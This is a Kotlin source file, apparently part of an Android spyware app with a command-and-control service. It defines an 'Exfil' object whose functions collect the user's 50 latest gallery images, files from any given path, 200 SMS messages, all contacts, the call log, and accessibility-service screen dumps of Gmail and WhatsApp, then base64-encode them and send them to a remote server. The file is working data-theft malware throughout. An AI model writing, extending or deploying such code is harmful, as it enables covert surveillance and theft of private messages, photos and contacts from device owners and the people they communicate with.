package com.fixo.gpt

import android.content.Context
import android.net.Uri
import android.os.Environment
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Telephony
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.File

object Exfil {

    private fun setStatus(s: String) {
        C2Service.lastStatus = s
    }

    private fun normPath(p: String): String {
        var path = p
        if (path.startsWith("/sdcard")) {
            path = path.replaceFirst("/sdcard", Environment.getExternalStorageDirectory().absolutePath)
        }
        return path
    }

    fun sendGallery(ctx: Context, net: Net?) {
        try {
            val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
            val cur = ctx.contentResolver.query(
                uri, null, null, null,
                "${MediaStore.Images.Media.DATE_ADDED} DESC"
            )
            val arr = JSONArray()
            cur?.use {
                var i = 0
                while (it.moveToNext() && i < 50) {
                    val id = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media._ID))
                    val p = Uri.withAppendedPath(uri, id.toString())
                    val bytes = try {
                        ctx.contentResolver.openInputStream(p)?.readBytes()
                    } catch (e: Exception) { null } ?: continue
                    val o = JSONObject()
                    o.put("name", it.getString(it.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME)))
                    o.put("b64", Base64.encodeToString(bytes, Base64.NO_WRAP))
                    arr.put(o)
                    i++
                }
            }
            net?.send(JSONObject().put("type", "gallery").put("data", arr))
            setStatus("gallery sent: ${arr.length()} items")
        } catch (e: Exception) {
            setStatus("gallery FAIL: ${e.message}")
        }
    }

    fun sendFiles(ctx: Context, path: String, net: Net?) {
        try {
            val realPath = normPath(path)
            val dir = File(realPath)
            if (!dir.exists()) {
                setStatus("files: path not found: $realPath")
                net?.send(JSONObject().put("type", "files").put("path", path).put("data", JSONArray()))
                return
            }
            val arr = JSONArray()
            dir.listFiles()?.forEach { f ->
                if (f.isDirectory) {
                    arr.put(JSONObject().put("name", f.name).put("type", "dir"))
                } else if (f.isFile && f.length() < 2_000_000) {
                    try {
                        arr.put(JSONObject()
                            .put("name", f.name)
                            .put("size", f.length())
                            .put("b64", Base64.encodeToString(f.readBytes(), Base64.NO_WRAP)))
                    } catch (_: Exception) {}
                }
            }
            net?.send(JSONObject().put("type", "files").put("path", path).put("data", arr))
            setStatus("files sent: ${arr.length()} items ($realPath)")
        } catch (e: Exception) {
            setStatus("files FAIL: ${e.message}")
        }
    }

    fun sendSms(ctx: Context, net: Net?) {
        try {
            val cur = ctx.contentResolver.query(
                Telephony.Sms.CONTENT_URI, null, null, null, "date DESC"
            )
            val arr = JSONArray()
            cur?.use {
                var i = 0
                while (it.moveToNext() && i < 200) {
                    arr.put(JSONObject()
                        .put("addr", it.getString(it.getColumnIndexOrThrow("address")))
                        .put("body", it.getString(it.getColumnIndexOrThrow("body")))
                        .put("date", it.getLong(it.getColumnIndexOrThrow("date"))))
                    i++
                }
            }
            net?.send(JSONObject().put("type", "sms").put("data", arr))
            setStatus("sms sent: ${arr.length()} items")
        } catch (e: Exception) {
            setStatus("sms FAIL: ${e.message}")
        }
    }

    fun sendContacts(ctx: Context, net: Net?) {
        try {
            val cur = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null, null, null, null
            )
            val arr = JSONArray()
            cur?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject()
                        .put("name", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                        .put("number", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))))
                }
            }
            net?.send(JSONObject().put("type", "contacts").put("data", arr))
            setStatus("contacts sent: ${arr.length()} items")
        } catch (e: Exception) {
            setStatus("contacts FAIL: ${e.message}")
        }
    }

    fun sendCallLog(ctx: Context, net: Net?) {
        try {
            val cur = ctx.contentResolver.query(
                android.provider.CallLog.Calls.CONTENT_URI,
                null, null, null, "date DESC"
            )
            val arr = JSONArray()
            cur?.use {
                var i = 0
                while (it.moveToNext() && i < 200) {
                    arr.put(JSONObject()
                        .put("number", it.getString(it.getColumnIndexOrThrow("number")))
                        .put("type", it.getInt(it.getColumnIndexOrThrow("type")))
                        .put("dur", it.getLong(it.getColumnIndexOrThrow("duration")))
                        .put("date", it.getLong(it.getColumnIndexOrThrow("date"))))
                    i++
                }
            }
            net?.send(JSONObject().put("type", "calllog").put("data", arr))
            setStatus("calllog sent: ${arr.length()} items")
        } catch (e: Exception) {
            setStatus("calllog FAIL: ${e.message}")
        }
    }

    fun sendGmail(net: Net?) {
        try {
            val dump = AccessService.dumpScreen()
            net?.send(JSONObject().put("type", "gmail").put("data", dump))
            setStatus("gmail sent: ${dump.length} chars")
        } catch (e: Exception) {
            setStatus("gmail FAIL: ${e.message}")
        }
    }

    fun sendWhatsApp(net: Net?) {
        try {
            val dump = AccessService.dumpScreen()
            net?.send(JSONObject().put("type", "whatsapp").put("data", dump))
            setStatus("whatsapp sent: ${dump.length} chars")
        } catch (e: Exception) {
            setStatus("whatsapp FAIL: ${e.message}")
        }
    }
}
